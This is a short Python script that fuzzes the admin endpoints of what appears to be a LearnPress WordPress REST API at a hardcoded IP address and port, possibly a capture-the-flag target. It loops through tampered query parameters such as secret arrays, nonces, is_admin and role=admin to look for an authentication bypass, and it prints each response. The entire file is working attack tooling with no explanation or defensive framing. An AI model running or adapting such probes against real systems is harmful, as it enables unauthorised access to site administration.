# -*- coding: utf-8 -*-
import json, requests, urllib3
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
B = BASE + "/lp-json/lp/v2"
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0"})

tests = [
    "?secret=", "?secret=1", "?secret=0", "?secret=admin", "?secret[]=1", "?secret[]=",
    "?secret[a]=1", "?secret=true", "?secret=null", "?secret[]=0&secret=0",
    "?token=1", "?key=1", "?nonce=1", "?_wpnonce=1", "?debug=1", "?internal=1",
    "?auth=1", "?admin=1", "?is_admin=1", "?role=admin", "?user=admin", "?id=0",
]
for t in tests:
    for ep in ["/admin/stats", "/admin/options"]:
        r = S.get(B + ep + t, timeout=20)
        body = (r.text or "").replace("\n", " ")[:160]
        print("%-28s %-16s [%s] %s" % (t, ep, r.status_code, body))
